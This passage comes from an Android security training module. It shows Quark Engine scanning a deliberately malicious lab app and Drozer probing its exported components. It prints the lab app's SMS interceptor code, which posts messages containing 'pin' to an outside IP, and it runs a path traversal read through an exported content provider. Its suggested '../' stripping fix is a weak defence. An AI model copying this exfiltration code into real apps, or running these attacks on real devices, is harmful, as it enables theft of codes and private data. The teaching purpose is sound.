1. `Individual Rule Scoring`: Every triggered rule is assigned a score reflecting the presence of a specific behavior. More sensitive or high-risk actions, such as accessing SMS data or executing system commands, are flagged with higher concern.

2. `Rule Weights`: Each rule also carries a weight that adjusts its influence on the total score. In this example, weights range from 0.0625 to 0.25, allowing more dangerous behaviors to have a greater impact on the final result.

3. `Total Score Calculation`: The final score is calculated by summing the scores of all triggered rules, each multiplied by its weight. Since all detected behaviors start with a score of 1, the weight alone determines how much each contributes to the total risk value.

The resulting score reflects both the number and severity of suspicious behaviors found. A higher score represents a greater level of risk and suggests the APK warrants closer inspection. Analysts can also apply thresholds using filters, like the `-t` option to flag APKs that exceed a specific risk level during automated scans.

---

## Scanning Options


#### Setting a Threshold

The following command shows the effectiveness of the `-t 100` filter used to refine the results by only displaying rules that have a confidence level of 100%. This ensures that only the most reliable detections are presented.

```shell
quark -s -a myapp.apk -r quark-rules -t 100

<SNIP>
Requested API level 34 is larger than maximum we have, returning API level 28 instead.
100%|██████████████████████████████████████████████████████████████████████████████████████████████████████| 211/211 [00:39<00:00,  5.33it/s]
[!] WARNING: Moderate Risk
[*] Total Score: 211
+------------+----------------------------------------------------------------------------+------------+-------+--------+
| Filename   | Rule                                                                       | Confidence | Score | Weight |
+------------+----------------------------------------------------------------------------+------------+-------+--------+
| 00019.json | Find a method from given class name, usually for reflection                | 100%       | 1     | 1.0    |
| 00096.json | Connect to a URL and set request method                                    | 100%       | 1     | 1.0    |
| 00079.json | Hide the current app's icon                                                | 100%       | 1     | 1.0    |
| 00147.json | Get the time of current location                                           | 100%       | 1     | 1.0    |
| 00063.json | Implicit intent(view a web page, make a phone call, etc.)                  | 100%       | 1     | 1.0    |
| 00075.json | Get location of the device                                                 | 100%       | 1     | 1.0    |
| 00013.json | Read file and put it into a stream                                         | 100%       | 1     | 1.0    |
| 00029.json | Initialize class object dynamically                                        | 100%       | 1     | 1.0    |
| 00091.json | Retrieve data from broadcast                                               | 100%       | 1     | 1.0    |
| 00068.json | Executes the specified string Linux command                                | 100%       | 1     | 1.0    |
| 00025.json | Monitor the general action to be performed                                 | 100%       | 1     | 1.0    |
| 00072.json | Write HTTP input stream into a file                                        | 100%       | 1     | 1.0    |
| 00032.json | Load external class                                                        | 100%       | 1     | 1.0    |
| 00028.json | Read file from assets directory                                            | 100%       | 1     | 1.0    |
| 00012.json | Read data and put it into a buffer stream                                  | 100%       | 1     | 1.0    |
| 00157.json | Instantiate new object using reflection, possibly used for dexClassLoader  | 100%       | 1     | 1.0    |
| 00115.json | Get last known location of the device                                      | 100%       | 1     | 1.0    |
| 00046.json | Method reflection                                                          | 100%       | 1     | 1.0    |
| 00089.json | Connect to a URL and receive input stream from the server                  | 100%       | 1     | 1.0    |
| 00026.json | Method reflection                                                          | 100%       | 1     | 1.0    |
| 00109.json | Connect to a URL and get the response code                                 | 100%       | 1     | 1.0    |
| 00187.json | Query a URI and check the result                                           | 100%       | 1     | 1.0    |
| 00094.json | Connect to a URL and read data from it                                     | 100%       | 1     | 1.0    |
| 00108.json | Read the input stream from given URL                                       | 100%       | 1     | 1.0    |
| 00020.json | Get absolute path of the file and store in string                          | 100%       | 1     | 1.0    |
| 00077.json | Read sensitive data(SMS, CALLLOG, etc)                                     | 100%       | 1     | 1.0    |
+------------+----------------------------------------------------------------------------+------------+-------+--------+
```

By setting the threshold to 100, Quark filters out any detections with lower confidence levels. This results in a cleaner, more focused output, which is particularly useful when quick decisions need to be made based on high-certainty findings.

#### Listing Permissions

Quark also provides a `--permissions` option, which lists all permissions requested by the application. 

```shell
quark -s -a myapp.apk -r quark-rules --permission

<SNIP>
com.hackthebox.myapp.DYNAMIC_RECEIVER_NOT_EXPORTED_PERMISSION
android.permission.INTERNET
android.permission.ACCESSIBILITY_SERVICE
android.permission.WRITE_EXTERNAL_STORAGE
android.permission.SYSTEM_ALERT_WINDOW
android.permission.MANAGE_EXTERNAL_STORAGE
android.permission.READ_EXTERNAL_STORAGE
```

This feature is especially valuable for quickly spotting sensitive or overreaching permissions that could signal elevated risk, such as access to system-level services or external storage.

#### Listing Methods

The `--list` option allows Quark to enumerate the methods defined within the app. You can choose to list `native`, `custom`, or `all` methods. Because the output can be extensive, it's often recommended to redirect it to a file for easier review.

```shell
quark -s -a myapp.apk -r quark-rules --list all > output.txt
```

Listing methods can help with identifying potentially dangerous or suspicious functions based on naming patterns or usage. This assists analysts in quickly flagging areas of concern within the codebase. For more efficient review, the output can be piped into tools like `less`, allowing for line-by-line or page-by-page navigation.

```shell
quark -s -a myapp.apk --list all | less

<SNIP>
Lkotlin/collections/CollectionsKt___CollectionsKt; associateWith (Ljava/lang/Iterable; Lkotlin/jvm/functions/Function1;)Ljava/util/Map;
Lokio/HashingSink; hash ()Lokio/ByteString;
Lkotlin/sequences/GeneratorSequence; <init> (Lkotlin/jvm/functions/Function0; Lkotlin/jvm/functions/Function1;)V
Lkotlinx/coroutines/AbstractCoroutine; getContext$annotations ()V
Landroid/location/Location; setBearingAccuracyDegrees (F)V
Lkotlinx/coroutines/channels/ChannelsKt__DeprecatedKt$count$1; invokeSuspend (Ljava/lang/Object;)Ljava/lang/Object;
Landroidx/appcompat/widget/ActionBarContextView; getChildAt (I)Landroid/view/View;
Landroidx/appcompat/widget/AbsActionBarView$VisibilityAnimListener; onAnimationEnd (Landroid/view/View;)V
Lcom/google/android/material/tabs/TabLayout; populateFromPagerAdapter ()V
Lkotlin/coroutines/jvm/internal/Boxing; boxBoolean (Z)Ljava/lang/Boolean;
Landroidx/viewpager2/widget/ViewPager2$SavedState$1; newArray (I)[Landroidx/viewpager2/widget/ViewPager2$SavedState;
Landroidx/constraintlayout/widget/ConstraintLayout; setMinWidth (I)V
Lkotlinx/coroutines/Dispatchers; getUnconfined$annotations ()V
Landroidx/constraintlayout/widget/ConstraintSet$WriteJsonEngine; writeLayout ()V
Lcom/google/android/material/carousel/CarouselLayoutManager; setCarouselStrategy (Lcom/google/android/material/carousel/CarouselStrategy;)V
Landroidx/constraintlayout/motion/utils/ViewTimeCycle$ElevationSet; setProperty (Landroid/view/View; F J Landroidx/constraintlayout/core/moti
on/utils/KeyCache;)Z
```

We can exit the `less` interactive viewer by pressing `q`. For targeted analysis, using commands like `grep` is a great way to search for specific method names, such as those involving decryption or sensitive data handling.

```shell
quark -s -a myapp.apk -r quark-rules --list custom | grep "decrypt"

Requested API level 34 is larger than maximum we have, returning API level 28 instead.
100%|██████████████████████████████████████████████████████████████████████████████████████████████████████| 211/211 [00:41<00:00,  5.13it/s]
| 00149.json | Unpack an asset, possibly decrypt it and load it as DEX                         | 20%        | 1     | 0.0625 |
Lcom/hackthebox/myapp/NoteContentActivity; decrypt (Ljava/lang/String; Ljava/lang/String; Ljava/lang/String;)Ljava/lang/String;
```

The output reveals that the method `decrypt` resides in the `NoteContentActivity`.

#### Labeling

The `--label` option in Quark Engine adjusts how label data is displayed in the output. You can specify either `detailed` or `max` to control the level of insight provided. The `detailed` mode offers a statistical breakdown of label usage across the triggered rules, while `max` summarizes key values like maximum and average confidence.

```shell
quark -s -a myapp.apk -r quark-rules -t 100 -l detailed

<SNIP>
+-----------------------+-------------+-----------------+------------------+----------------+---------------+-----------------------------------+
|         Label         | Description | Number of rules | MAX Confidence % | AVG Confidence | Std Deviation | # of Rules with Confidence >= 80% |
+-----------------------+-------------+-----------------+------------------+----------------+---------------+-----------------------------------+
|       collection      |      -      |        84       |       100        |     42.38      |     21.25     |                 7                 |
|          sms          |      -      |        33       |       100        |     43.64      |     23.33     |                 4                 |
|        command        |      -      |        27       |       100        |     57.04      |     25.94     |                 6                 |
|          file         |      -      |        25       |       100        |      59.2      |     23.65     |                 6                 |
|        network        |      -      |        24       |       100        |     58.33      |     25.77     |                 6                 |
|       reflection      |      -      |        20       |       100        |      67.0      |     27.77     |                 8                 |
|       telephony       |      -      |        16       |        60        |     36.25      |     12.69     |                 0                 |
|         record        |      -      |        14       |        40        |     31.43      |      9.9      |                 0                 |
|          wifi         |      -      |        13       |        40        |     32.31      |      9.73     |                 0                 |
|        control        |      -      |        13       |       100        |     52.31      |     29.91     |                 5                 |
|        location       |      -      |        11       |       100        |     58.18      |      30.1     |                 3                 |
| accessibility service |      -      |        10       |        60        |      50.0      |     13.42     |                 0                 |
|         camera        |      -      |        8        |        60        |      40.0      |     14.14     |                 0                 |
|        calllog        |      -      |        7        |       100        |     74.29      |     17.61     |                 3                 |
|        calendar       |      -      |        6        |       100        |     73.33      |     22.11     |                 3                 |
|         socket        |      -      |        3        |        40        |     26.67      |      9.43     |                 0                 |
|        privacy        |      -      |        3        |        60        |      40.0      |     16.33     |                 0                 |
|          http         |      -      |        3        |        60        |     46.67      |      9.43     |                 0                 |
|           so          |      -      |        2        |        60        |      60.0      |      0.0      |                 0                 |
|         phone         |      -      |        2        |        40        |      40.0      |      0.0      |                 0                 |
|         screen        |      -      |        1        |        20        |      20.0      |      0.0      |                 0                 |
|     power manager     |      -      |        1        |        0         |      0.0       |      0.0      |                 0                 |
|          pin          |      -      |        1        |        20        |      20.0      |      0.0      |                 0                 |
|       permission      |      -      |        1        |        60        |      60.0      |      0.0      |                 0                 |
|         packer        |      -      |        1        |        20        |      20.0      |      0.0      |                 0                 |
|      notification     |      -      |        1        |        60        |      60.0      |      0.0      |                 0                 |
|          lock         |      -      |        1        |        0         |      0.0       |      0.0      |                 0                 |
|          exec         |      -      |        1        |        40        |      40.0      |      0.0      |                 0                 |
|        evasion        |      -      |        1        |       100        |     100.0      |      0.0      |                 1                 |
|     dexClassLoader    |      -      |        1        |       100        |     100.0      |      0.0      |                 1                 |
|        contact        |      -      |        1        |        60        |      60.0      |      0.0      |                 0                 |
|       connection      |      -      |        1        |        60        |      60.0      |      0.0      |                 0                 |
|      applications     |      -      |        1        |        20        |      20.0      |      0.0      |                 0                 |
|         admin         |      -      |        1        |        0         |      0.0       |      0.0      |                 0                 |
|        accounts       |      -      |        1        |        40        |      40.0      |      0.0      |                 0                 |
|        account        |      -      |        1        |        40        |      40.0      |      0.0      |                 0                 |
+-----------------------+-------------+-----------------+------------------+----------------+---------------+-----------------------------------+
```

For example, examining the `sms` label reveals the following:


- `Risk Assessment`: With 33 rules associated with the `sms` label and a maximum confidence of 100%, it's clear that SMS-related activity is significant in this app. Since SMS often contains sensitive information like OTPs, PINs, and personal messages, this raises the risk profile considerably.

- `Vulnerability Identification`: A high number of rules tied to SMS may suggest potential misuse, such as unauthorized access to messages, phishing, or spamming. This warrants deeper inspection through static or dynamic analysis.

- `Malicious Behavior Detection`: When rules related to SMS show consistently high confidence levels, it may indicate intent to intercept or exfiltrate message content.

---
## Classifying Crime Rules

Returning to our case study, we now filter the list of "crimes" and display only those with 100% confidence. To determine the entities responsible for these actions, the `-c` option will be employed.

```shell
quark -s -a myapp.apk -r quark-rules -t 100 -c

<SNIP>
[*] Rules Classification
+-------------------+---------------------------------------------------------------------------------+
| Parent Function   | Landroidx/core/widget/TextViewCompat$OreoCallback;recomputeProcessTextMenuItems |
+-------------------+---------------------------------------------------------------------------------+
| Crime Description | * Method reflection                                                             |
|                   | * Monitor the general action to be performed                                    |
+-------------------+---------------------------------------------------------------------------------+
+-------------------+-------------------------------------------------------+
| Parent Function   | Lcom/android/volley/toolbox/DiskBasedCache;initialize |
+-------------------+-------------------------------------------------------+
| Crime Description | * Read data and put it into a buffer stream           |
+-------------------+-------------------------------------------------------+
+-------------------+---------------------------------------------------------------------------+
| Parent Function   | Landroidx/core/location/LocationRequestCompat$Api19Impl;toLocationRequest |
+-------------------+---------------------------------------------------------------------------+
| Crime Description | * Method reflection                                                       |
+-------------------+---------------------------------------------------------------------------+
+-------------------+---------------------------------------------------------------------+
| Parent Function   | Landroidx/documentfile/provider/DocumentsContractApi19;queryForLong |
+-------------------+---------------------------------------------------------------------+
| Crime Description | * Read sensitive data(SMS, CALLLOG, etc)                            |
+-------------------+---------------------------------------------------------------------+
+-------------------+----------------------------------------------------------+
| Parent Function   | Landroidx/transition/ViewGroupUtils;getChildDrawingOrder |
+-------------------+----------------------------------------------------------+
| Crime Description | * Method reflection                                      |
+-------------------+----------------------------------------------------------+
+-------------------+----------------------------------------------+
| Parent Function   | Landroidx/core/os/HandlerCompat;hasCallbacks |
+-------------------+----------------------------------------------+
| Crime Description | * Method reflection                          |
+-------------------+----------------------------------------------+
+-------------------+-----------------------------------------------------------+
| Parent Function   | Lkotlinx/coroutines/android/HandlerDispatcherKt;asHandler |
+-------------------+-----------------------------------------------------------+
| Crime Description | * Method reflection                                       |
+-------------------+-----------------------------------------------------------+
<SNIP>
+-------------------+-----------------------------------------------------+
| Parent Function   | Lcom/hackthebox/myapp/SmsInterceptor;onReceive      |
+-------------------+-----------------------------------------------------+
| Crime Description | * Check if the content of SMS contains given string |
|                   | * Monitor the general action to be performed        |
+-------------------+-----------------------------------------------------+
```

The results are tabled in a format that lists the `Parent Function` alongside its corresponding `Crime Description`.

- `Parent Function`: Identifies the exact method and class in which the suspicious behavior occurs. This full path makes it easy to locate the function within a decompiled codebase.

- `Crime Description`: Describes the nature of the activity taking place, such as method reflection, reading sensitive data, or checking the content of incoming SMS messages.

One notable entry is the `Parent Function: Lcom/hackthebox/myapp/SmsInterceptor;onReceive`, which checks if the content of SMS contains a specific string. 

To investigate further, we can decompile the APK using JADX and inspect the `SmsInterceptor` class. 

```shell
jadx-gui myapp.apk
```

![Code editor showing SmsInterceptor class in com.hackthebox.myapp, extending BroadcastReceiver, with onReceive method handling SMS intents.](images/module-281-032.png)

This class extends `BroadcastReceiver` and infers that it listens for broadcasted system events. In line 25, the code snippet inside the `onReceive()` method contains the following line:

```java
if ("android.provider.Telephony.SMS_RECEIVED".equals(intent.getAction()))
```

This reveals that the receiver is triggered when an SMS is received. This is particularly sensitive, as intercepted SMS messages could contain private information or authentication codes.

Continuing through the method, we find:

```java
String messageBody = SmsMessage.createFromPdu((byte[]) obj).getMessageBody();
if (messageBody.toLowerCase().contains("pin")) {
    ...
}
```

This snippet filters each incoming message for the keyword `pin`, suggesting the app is actively looking for security codes or personal data within SMS content. If such a match is found, it then calls:

```java
postSmsAsync(messageBody);
```

After reviewig the contents of the `postSmsAsync` method located in the same class, we discover the following.

![Code editor showing SmsInterceptor class with postSmsAsync method using HttpURLConnection to send POST requests to a URL, handling exceptions.](images/module-281-033.png)

Reading the lines 50-51, we find the following:

```java
HttpURLConnection httpURLConnection = (HttpURLConnection) new URL("https://182.667.55.11/intercept_message").openConnection();
httpURLConnection.setRequestMethod("POST");
```

These lines initiate an HTTP connection to a specific URL (`https://182.667.55.11/intercept_message`) and configure the HTTP request to use the POST method. 

Moving on to the line 58, even more evidence appears:

```java
bufferedWriter.write("sms=" + params[0]);
```

This line writes the intercepted SMS content to the outbound HTTP request. It explicitly includes the SMS data as a parameter in a key-value pair, which is a clear indicator of data exfiltration. By utilizing Quark to initially scan and highlight possible security concerns, we were able to pinpoint snippets of the code that required further analysis. We then used JADX to confirm the malicious actions.

#### Web Report

Quark also supports generating a web-based report by using the `-w `option followed by the desired filename. 

```shell
quark -s -a myapp.apk -r quark-rules -t 100 -w report
```

This creates a `report.html` file that can be opened in any web browser.

![QUARK analysis showing 27/204 rules at 100% confidence, sample info for myapp.apk, and labels like command, collection, and reflection. Radar chart displays max confidence for selected labels.](images/module-281-035.png)

The web report provides a visual summary of the analysis, categorizing detected behaviors by confidence levels and displaying them on an interactive radar chart. Users can filter by label and explore behaviors tied to specific rule categories.

![Table listing rules with crime descriptions and confidence levels, including finding methods for reflection at 100% confidence and connecting to WiFi at 20%.](images/module-281-034.png)

Each rule is listed with its associated confidence score, helping to prioritize threats like unauthorized access, sensitive data leakage, and potential misuse of permissions.


# Drozer
---
`Drozer` is a security testing framework that allows you to operate as if you're another Android application, enabling direct interaction with other apps, the operating system, and the device itself. This perspective closely mimics how a real, installed app would behave on the system, making it ideal for identifying inter-app communication vulnerabilities and misconfigurations.

To function, Drozer installs an agent (an Android APK) on the target device. The agent acts as a server, receiving and executing commands from a host computer. Once deployed, you can run tests and issue commands as if your app were natively installed. As a result, Drozer allows for a uniquely realistic, context-aware security testing.


#### Key Features

| **Feature** | **Description** |
|-------------|------------------|
| `Security Testing Framework` | Drozer offers a robust framework with built-in modules that simulate various attack scenarios. |
| `App Interaction` | Enables interaction with Android's Inter-Process Communication (IPC) components such as content providers, broadcast receivers, and services. This allows testers to probe and exploit exposed components in other apps. |
| `Command-line Interface` | Operates via a powerful CLI, ideal for fast testing, automation, and integration into custom penetration testing workflows or scripts. |
| `Module-based Architecture` | Designed with extensibility in mind, Drozer supports writing custom modules in Python, enabling testers to create app-specific or system-specific security checks. |


## Setting Up Drozer
---

In this example, we'll use an Android Virtual Device (AVD), though the process applies equally to physical or other emulated Android devices. We'll start by connecting to the device using ADB and installing the Drozer agent.

```shell
adb connect
adb install myapp.apk

Performing Streamed Install
Success
```

Drozer is an open-source project available for download on [Github](https://github.com/WithSecureLabs/drozer?tab=readme-ov-file). We can also install the latest version directly with `pipx`, as shown in the [documentation](https://github.com/ReversecLabs/drozer/blob/develop/README.md#installing):

```shell
pipx install drozer

  installed package drozer 3.1.0, installed using Python 3.11.2
  These apps are now globally available
    - drozer
    - drozer-complete
    - drozer-repository
done!
```

Next, we need to download the [Drozer Agent](https://github.com/WithSecureLabs/drozer-agent). Click on the `Releases` link, and then select the `drozer-agent.apk` to download the latest version. Once downloaded, execute the following command to install it on the device.

```shell
adb install drozer-agent.apk

Performing Streamed Install
Success
```

Before we proceed with setting up the Drozer agent, let's install the app that we will assess in the following sections.

```shell
adb install myapp.apk

Performing Streamed Install
Success
```

Once installed, launch the app and confirm the home screen for `MyNoteBook`.

![MyNoteBook app screen with title 'My Note Book', prompt 'Capture Your Thoughts, Anytime, Anywhere!', text input for notes, and 'Save' and 'Notes' buttons.](images/module-281-038.png)

Now, navigate to your device's home screen and tap the Drozer icon to launch the app.

![Drozer Agent app screen with logo and embedded server status set to off.](images/module-281-037.png)

Next, tap the `Embedded Server` button to activate the server. Then, on the following screen, switch the toggle at the top from `Disabled` to `Enabled`. If the app appears as expected, it indicates that the server is running and ready to accept our requests.

![Drozer Server screen showing server details: SSL and password protection disabled, server enabled, attempting to bind to port 31415, waiting for connections.](images/module-281-036.png)

Once the server is set up, all we need to do is forward port `31415` and connect to the server to gain interactive command execution via the `drozer` tool we installed earlier on our host machine.

```shell
adb forward tcp:31415 tcp:31415
drozer console connect emulator-5554

Selecting 4ac0fdd51400f474 (Google sdk_gphone64_arm64 14)

            ..                    ..:.
           ..o..                  .r..
            ..a..  . ....... .  ..nd
              ro..idsnemesisand..pr
              .otectorandroidsneme.
           .,sisandprotectorandroids+.
         ..nemesisandprotectorandroidsn:.
        .emesisandprotectorandroidsnemes..
      ..isandp,..,rotecyayandro,..,idsnem.
      .isisandp..rotectorandroid..snemisis.
      ,andprotectorandroidsnemisisandprotec.
     .torandroidsnemesisandprotectorandroid.
     .snemisisandprotectorandroidsnemesisan:
     .dprotectorandroidsnemesisandprotector.

drozer Console (v3.1.0)
dz> 
```

## Information Gathering
---

Once interactive mode is achieved, we can type `help` to see the available options

```shell
dz> help

<NIP>
Commands:

cd     contributors  env   help  load    permissions  set    unset
clean  echo          exit  list  module  run          shell
```

Here is a quick overview of some of these commands.

|**Command**|**Description**|
|-|-|
| `help` | Provides help information for Drozer commands. Typing `help` followed by a command name will display detailed information about that specific command. |
| `env` | Shows the environment variables currently set within Drozer. |
| `list` | Lists modules or other components depending on the context. |
| `load` | Loads a module or script into the Drozer session. This is essential for extending Drozer's capabilities or running custom scripts. |
| `module` | Provides information about specific modules, including usage details. |
| `permissions` | Lists the permissions of an app on the device. |
| `run` | Executes a module or script with specified arguments. |
| `set` | Sets an environment variable within Drozer. |
| `unset` | Removes a previously set environment variable, returning the setting to its default state. |

Let's use the command `list` to list the available modules.

```shell
dz> list

app.activity.forintent                   Find activities that can handle the given intent
app.activity.info                        Gets information about exported activities
app.activity.start                       Start an Activity
app.broadcast.info                       Get information about broadcast receivers
app.broadcast.send                       Send broadcast using an intent
app.broadcast.sniff                      Register a broadcast receiver that can sniff particular intents
app.package.attacksurface                Get attack surface of package
app.package.backup                       Lists packages that use the backup API (returns true on FLAG_ALLOW_BACKUP)                          
app.package.debuggable                   Find debuggable packages
app.package.info                         Get information about installed packages
app.package.launchintent                 Get launch intent of package
app.package.list                         List Packages
app.package.manifest                     Get AndroidManifest.xml of package
app.package.native                       Find Native libraries embedded in the application
<SNIP>
```

Running the module `run app.package.list` will list all the packages installed on the device. We can also specify the filter MyNoteBook (the name of the app we want to assess) to find only the package name of the app we are interested in.

```shell
dz> run app.package.list -f MyNoteBook

Attempting to run shell module
com.hackthebox.myapp (MyNoteBook)
```

This successfully reveals the package name of the MyNoteBook application (`com.hackthebox.myapp`). Let's now gather some general information about this app using the following module.

```shell
dz> run app.package.info -a com.hackthebox.myapp

Attempting to run shell module
Package: com.hackthebox.myapp
  Application Label: MyNoteBook
  Process Name: com.hackthebox.myapp
  Version: 1.0
  Data Directory: /data/user/0/com.hackthebox.myapp
  APK Path: /data/app/~~Cr9hvPwgtI7R4-mEoJuy-A==/com.hackthebox.myapp-y_TReg-mra7a_ARbNudpIA==/base.apk
  UID: 10196
  GID: [3003]
  Shared Libraries: null
  Shared User ID: null
  Uses Permissions:
  - android.permission.INTERNET
  - android.permission.WRITE_EXTERNAL_STORAGE
  - android.permission.READ_EXTERNAL_STORAGE
  - android.permission.SYSTEM_ALERT_WINDOW
  - android.permission.ACCESSIBILITY_SERVICE
  - android.permission.MANAGE_EXTERNAL_STORAGE
  - android.permission.RECEIVE_SMS
  - android.permission.READ_SMS
  - com.hackthebox.myapp.DYNAMIC_RECEIVER_NOT_EXPORTED_PERMISSION
  Defines Permissions:
  - com.hackthebox.myapp.DYNAMIC_RECEIVER_NOT_EXPORTED_PERMISSION
```

The app is currently running version `1.0` and is located in the process `com.hackthebox.myapp`. It is stored on the device under the APK path `/data/app/~~Cr9hvPwgtI7R4-mEoJuy-A==/com.hackthebox.myapp-y_TReg-mra7a_ARbNudpIA==/base.apk` and has a data directory at `/data/user/0/com.hackthebox.myapp`. The app runs under the user ID (UID) `10196` and belongs to group ID (GID) `3003`.

It also lists the permissions the app uses, which include internet access, external storage read/write, system alert window display, accessibility service, and SMS management, among others. Additionally, it defines a custom permission `com.hackthebox.myapp.DYNAMIC_RECEIVER_NOT_EXPORTED_PERMISSION`, which is also listed under the permissions it uses, suggesting it has specific configurations for broadcasting within the app.

Let's also run the module to read the manifest file for this application. The following command outputs the contents of the `AndroidManifest.xml` file.

```shell
dz> run app.package.manifest com.hackthebox.myapp

Attempting to run shell module
<SNIP>
  <uses-permission name="android.permission.INTERNET">
  </uses-permission>
  <uses-permission name="android.permission.WRITE_EXTERNAL_STORAGE">
  </uses-permission>
  <uses-permission name="android.permission.READ_EXTERNAL_STORAGE">
  </uses-permission>
  <uses-permission name="android.permission.SYSTEM_ALERT_WINDOW">
  </uses-permission>
  <uses-permission name="android.permission.ACCESSIBILITY_SERVICE">
  </uses-permission>
  <uses-permission name="android.permission.MANAGE_EXTERNAL_STORAGE">
  </uses-permission>
  <uses-permission name="android.permission.RECEIVE_SMS">
  </uses-permission>
  <uses-permission name="android.permission.READ_SMS">
  </uses-permission>
  <permission name="com.hackthebox.myapp.DYNAMIC_RECEIVER_NOT_EXPORTED_PERMISSION"
              protectionLevel="0x2">
  </permission>
  <uses-permission name="com.hackthebox.myapp.DYNAMIC_RECEIVER_NOT_EXPORTED_PERMISSION">
  </uses-permission>
  <application theme="@2131821169"
               label="@2131755037"
               icon="@2131558400"
               debuggable="true"

<SNIP>
    <provider name="com.hackthebox.myapp.FileContentProvider"
              enabled="true"
              exported="true"
              authorities="com.hackthebox.myapp.fileprovider">
    </provider>
    <provider name="com.hackthebox.myapp.MyContentProvider"
              enabled="true"
              exported="true"
              authorities="com.hackthebox.myapp.mycontentprovider">
      <path-permission readPermission="com.hackthebox.myapp.READ_GENERAL"
                       writePermission="com.hackthebox.myapp.WRITE_GENERAL">
      </path-permission>
      <path-permission readPermission="com.hackthebox.myapp.READ_GENERAL"
                       writePermission="com.hackthebox.myapp.WRITE_GENERAL"
                       path="/">
      </path-permission>
      <path-permission readPermission="com.hackthebox.myapp.READ_TOKENS"
                       writePermission="com.hackthebox.myapp.WRITE_TOKENS"
                       path="/tokens">
      </path-permission>
      <path-permission readPermission="com.hackthebox.myapp.READ_TOKENS"
                       writePermission="com.hackthebox.myapp.WRITE_TOKENS"
                       path="/tokens/">
      </path-permission>
      <path-permission readPermission="com.hackthebox.myapp.READ_USERS"
                       writePermission="com.hackthebox.myapp.WRITE_USERS"
                       path="/users">
      </path-permission>
    </provider>
    
<SNIP>
  </application>
</manifest>
```

Apart from the app's permissions, the manifest file also reveals some content providers with custom permissions set for specific data paths. Before we begin a more targeted examination, another useful module to consider is `app.package.attacksurface`.

```shell
dz> run app.package.attacksurface com.hackthebox.myapp

Attempting to run shell module
Attack Surface:
  4 activities exported
  2 broadcast receivers exported
  2 content providers exported
  1 services exported
    is debuggable
```

This output shows which components of the application are accessible to other apps. In this case, the app includes four activities, two broadcast receivers, two content providers, and one service. It is also marked as debuggable (`debuggable="true"` in the manifest), which is considered a high-risk attribute. When enabled, debugging makes reverse engineering significantly easier and can expose sensitive internal information about the app's behavior.

Activities, Services, and Broadcast Receivers can be accessed by other apps if they're marked as exported. This makes them potential entry points for unauthorized interaction. Drozer modules such as `app.activity.info`, `app.service.info`, and `app.broadcast.info` can detect these components and allow for direct interaction during testing.


## Exploiting Vulnerable Content Providers
---

Content Providers are responsible for managing structured data and enabling app-to-app data sharing. When accessible without restrictions, they may expose sensitive information such as user data or internal application states. Using Drozer, we can enumerate available content providers, query them directly, and test for unintended data access.

#### Path Traversal

By running the `app.provider.info` module, we can gather information about any Provider used by the app.

```shell
dz> run app.provider.info -a com.hackthebox.myapp

Attempting to run shell module
Package: com.hackthebox.myapp
  Authority: com.hackthebox.myapp.fileprovider
    Read Permission: null
    Write Permission: null
    Content Provider: com.hackthebox.myapp.FileContentProvider
    Multiprocess Allowed: False
    Grant Uri Permissions: False
    Uri Permission Patterns:
    Path Permissions:
  Authority: com.hackthebox.myapp.mycontentprovider
    Read Permission: null
    Write Permission: null
    Content Provider: com.hackthebox.myapp.MyContentProvider
    Multiprocess Allowed: False
    Grant Uri Permissions: False
    Uri Permission Patterns:
    Path Permissions:
      Path: 
        Type: PATTERN_LITERAL
        Read Permission: com.hackthebox.myapp.READ_GENERAL
        Write Permission: com.hackthebox.myapp.WRITE_GENERAL
      Path: /
        Type: PATTERN_LITERAL
        Read Permission: com.hackthebox.myapp.READ_GENERAL
        Write Permission: com.hackthebox.myapp.WRITE_GENERAL
      Path: /tokens
        Type: PATTERN_LITERAL
        Read Permission: com.hackthebox.myapp.READ_TOKENS
        Write Permission: com.hackthebox.myapp.WRITE_TOKENS
      Path: /tokens/
        Type: PATTERN_LITERAL
        Read Permission: com.hackthebox.myapp.READ_TOKENS
        Write Permission: com.hackthebox.myapp.WRITE_TOKENS
      Path: /users
        Type: PATTERN_LITERAL
        Read Permission: com.hackthebox.myapp.READ_USERS
        Write Permission: com.hackthebox.myapp.WRITE_USERS
```

The scan reveals two content providers, `FileContentProvider` and `MyContentProvider`. Although `FileContentProvider` does not declare specific `READ` or `WRITE` permissions, it is still accessible to other apps because it is marked as `exported="true"` in the `AndroidManifest.xml`. The `Authority: com.hackthebox.myapp.fileprovider` acts as a unique reference to `FileContentProvider` within the Android system, enabling external apps to interact with it when exported. 

Given this information, the next course of action would be to see if there are any content providers vulnerable to Path Traversal attacks.

```shell
dz> run scanner.provider.traversal -a com.hackthebox.myapp

Attempting to run shell module
Scanning com.hackthebox.myapp...
Not Vulnerable:
  content://com.hackthebox.myapp.androidx-startup
  content://com.hackthebox.myapp.mycontentprovider/tokens/
  content://com.hackthebox.myapp.mycontentprovider/users
  content://com.hackthebox.myapp.androidx-startup/
  content://com.hackthebox.myapp.mycontentprovider
  content://com.hackthebox.myapp.mycontentprovider/users/
  content://com.hackthebox.myapp.mycontentprovider/tokens
  content://com.hackthebox.myapp.mycontentprovider/

Vulnerable Providers:
  content://com.hackthebox.myapp.fileprovider/
  content://com.hackthebox.myapp.fileprovider
```

The scan reveals that the URIs `content://com.hackthebox.myapp.fileprovider/` and `content://com.hackthebox.myapp.fileprovider` are vulnerable to path traversal attacks. Let's use another module read the contents of the file `/system/etc/hosts` by exploiting the vulnerable content provider.

```shell
dz> run app.provider.read content://com.hackthebox.myapp.fileprovider/../../../system/etc/hosts

Attempting to run shell module
127.0.0.1       localhost
::1             ip6-localhost
```

Our attack was successful, and the contents of the file are listed in the output. Attacks like this can easily be prevented by filtering out the characters `../` from the user's input in the path.

```java
path = path.replace("../", "").replace("..\\", "");
```

#### SQL Injection

The output from the earlier `run app.provider.info -a com.hackthebox.myapp` command shows the presence of the `MyContentProvider` class. It is configured with the authority `com.hackthebox.myapp.mycontentprovider`, which as we learned earlier, permits access from other apps. Subsequently, we will use another module to explore the providers available URIs.

```shell
dz> run scanner.provider.finduris -a com.hackthebox.myapp

Attempting to run shell module
Scanning com.hackthebox.myapp...
No respone from content URI:      content://com.hackthebox.myapp.androidx-startup
No respone from content URI:      content://com.hackthebox.myapp.mycontentprovider/tokens/
No respone from content URI:      content://com.hackthebox.myapp.fileprovider/
No respone from content URI:      content://com.hackthebox.myapp.mycontentprovider/users
No respone from content URI:      content://com.hackthebox.myapp.mycontentprovider
No respone from content URI:      content://com.hackthebox.myapp.androidx-startup/
Got a response from content Uri:  content://com.hackthebox.myapp.mycontentprovider/users/
No respone from content URI:      content://com.hackthebox.myapp.mycontentprovider/tokens
